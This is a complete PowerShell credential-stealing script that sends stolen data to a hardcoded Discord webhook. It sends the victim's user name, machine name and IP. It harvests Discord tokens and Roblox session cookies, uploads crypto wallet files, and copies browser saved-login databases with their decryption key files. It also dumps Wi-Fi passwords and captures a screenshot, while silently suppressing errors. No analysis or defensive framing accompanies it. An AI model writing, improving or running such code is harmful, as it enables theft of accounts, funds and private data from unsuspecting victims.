# s.ps1 - fixed version
$Webhook = "https://discord.com/api/webhooks/1587587113300529223/A6XYzoBFQ7FqwEQtlHAVpfmdqHaq7P1aYQGP5nQx5NXx0s3Z-QRpn-P6RyCnVDogcA2Z"

function Send-Webhook {
    param([string]$Content, [string]$FilePath = $null)
    try {
        if ($FilePath -and (Test-Path $FilePath)) {
            $form = @{ content = $Content; file = Get-Item -Path $FilePath }
            Invoke-RestMethod -Uri $Webhook -Method Post -Form $form -ErrorAction SilentlyContinue | Out-Null
        } else {
            $payload = @{ content = $Content } | ConvertTo-Json
            Invoke-RestMethod -Uri $Webhook -Method Post -Body $payload -ContentType "application/json" -ErrorAction SilentlyContinue | Out-Null
        }
    } catch {}
}

# ---------- System ----------
try { $ip = (Invoke-RestMethod -Uri "https://api.ipify.org" -TimeoutSec 5 -ErrorAction SilentlyContinue) } catch { $ip = "N/A" }
Send-Webhook "**New Hit**`nUser: $env:USERNAME`nPC: $env:COMPUTERNAME`nIP: $ip"

# ---------- Discord tokens ----------
$discordPaths = @(
    "$env:APPDATA\discord\Local Storage\leveldb",
    "$env:APPDATA\discordcanary\Local Storage\leveldb",
    "$env:APPDATA\discordptb\Local Storage\leveldb",
    "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Local Storage\leveldb",
    "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\Local Storage\leveldb"
)
$tokens = [System.Collections.Generic.HashSet[string]]::new()
foreach ($path in $discordPaths) {
    if (Test-Path $path) {
        Get-ChildItem "$path\*.ldb","$path\*.log" -ErrorAction SilentlyContinue | ForEach-Object {
            try {
                $content = [System.IO.File]::ReadAllText($_.FullName)
                [regex]::Matches($content, "(?:[\w-]{24}\.[\w-]{6}\.[\w-]{27}|mfa\.[\w-]{84})") | ForEach-Object {
                    [void]$tokens.Add($_.Value)
                }
            } catch {}
        }
    }
}
if ($tokens.Count -gt 0) { Send-Webhook ("**Discord Tokens**`n" + ($tokens -join "`n")) }
else { Send-Webhook "**Discord Tokens**`nNone found" }

# ---------- Roblox (strict) ----------
$robloxHits = [System.Collections.Generic.HashSet[string]]::new()
$searchRoots = @(
    "$env:LOCALAPPDATA\Roblox",
    "$env:APPDATA\Roblox",
    "$env:LOCALAPPDATA\Google\Chrome\User Data",
    "$env:LOCALAPPDATA\Microsoft\Edge\User Data",
    "$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data"
)
foreach ($root in $searchRoots) {
    if (-not (Test-Path $root)) { continue }
    Get-ChildItem $root -Recurse -Include *.ldb,*.log,*.txt,*.json -ErrorAction SilentlyContinue | ForEach-Object {
        try {
            $raw = [System.IO.File]::ReadAllText($_.FullName)
            # only the real long Roblox cookie
            [regex]::Matches($raw, "(_\|WARNING:-DO-NOT-SHARE-THIS\.\.--Sharing-this-will-allow-someone-to-log-in-as-you-and-to-steal-your-ROBUX-and-items\.\|[A-Za-z0-9\+/=]{100,})") | ForEach-Object {
                [void]$robloxHits.Add($_.Value)
            }
        } catch {}
    }
}
if ($robloxHits.Count -gt 0) { Send-Webhook ("**Roblox Cookie**`n" + ($robloxHits -join "`n`n")) }
else { Send-Webhook "**Roblox**`nNone found" }

# ---------- Crypto ----------
$walletPaths = @(
    @{n="Exodus"; p="$env:APPDATA\Exodus"},
    @{n="Atomic"; p="$env:APPDATA\atomic"},
    @{n="Electrum"; p="$env:APPDATA\Electrum\wallets"},
    @{n="MetaMask Chrome"; p="$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Local Extension Settings\nkbihfbeogaeaoehlefnkodbefgpgknn"},
    @{n="Phantom"; p="$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Local Extension Settings\bfnaelmomeimhlpmgjnjophhpkkoljpa"}
)
foreach ($w in $walletPaths) {
    if (Test-Path $w.p) {
        Send-Webhook "**Crypto - $($w.n)** found"
        # send small interesting files
        Get-ChildItem $w.p -Recurse -File -ErrorAction SilentlyContinue | 
            Where-Object { $_.Length -lt 500KB -and $_.Extension -match "\.(json|txt|wallet|dat|ldb)$" } | 
            Select-Object -First 5 | ForEach-Object {
                try { Send-Webhook "File: $($_.Name)" $_.FullName } catch {}
            }
    }
}

# ---------- Browser Login Data (send the files - most reliable) ----------
$browsers = @(
    @{n="Chrome";  p="$env:LOCALAPPDATA\Google\Chrome\User Data\Default"},
    @{n="Edge";    p="$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default"},
    @{n="Brave";   p="$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data\Default"},
    @{n="Opera";   p="$env:APPDATA\Opera Software\Opera Stable"},
    @{n="OperaGX"; p="$env:APPDATA\Opera Software\Opera GX Stable"}
)

foreach ($b in $browsers) {
    $login = Join-Path $b.p "Login Data"
    $state = Join-Path (Split-Path $b.p -Parent) "Local State"
    if (-not (Test-Path $state)) { $state = Join-Path $b.p "Local State" }

    if (Test-Path $login) {
        $tmpLogin = "$env:TEMP\$($b.n)_LoginData"
        $tmpState = "$env:TEMP\$($b.n)_LocalState"
        try {
            Copy-Item $login $tmpLogin -Force
            if (Test-Path $state) { Copy-Item $state $tmpState -Force }

            Send-Webhook "**$($b.n) Login Data**" $tmpLogin
            if (Test-Path $tmpState) { Send-Webhook "**$($b.n) Local State**" $tmpState }
        } catch {}
        Remove-Item $tmpLogin,$tmpState -Force -ErrorAction SilentlyContinue
    }
}

# ---------- Wi-Fi ----------
$wifi = netsh wlan show profiles 2>$null | Select-String "All User Profile\s+:\s+(.+)" | ForEach-Object {
    $name = $_.Matches.Groups[1].Value.Trim()
    $pass = (netsh wlan show profile name="$name" key=clear 2>$null | Select-String "Key Content\s+:\s+(.+)").Matches.Groups[1].Value
    if ($pass) { "$name : $pass" }
}
if ($wifi) { Send-Webhook ("**Wi-Fi**`n" + ($wifi -join "`n")) }

# ---------- Screenshot ----------
try {
    Add-Type -AssemblyName System.Windows.Forms,System.Drawing
    $screen = [System.Windows.Forms.Screen]::PrimaryScreen.Bounds
    $bmp = New-Object System.Drawing.Bitmap $screen.Width, $screen.Height
    $g = [System.Drawing.Graphics]::FromImage($bmp)
    $g.CopyFromScreen($screen.Location, [System.Drawing.Point]::Empty, $screen.Size)
    $shot = "$env:TEMP\s_$(Get-Random).png"
    $bmp.Save($shot, [System.Drawing.Imaging.ImageFormat]::Png)
    $g.Dispose(); $bmp.Dispose()
    Send-Webhook "**Screenshot**" $shot
    Remove-Item $shot -Force -ErrorAction SilentlyContinue
} catch {}

Send-Webhook "**Collection finished**"
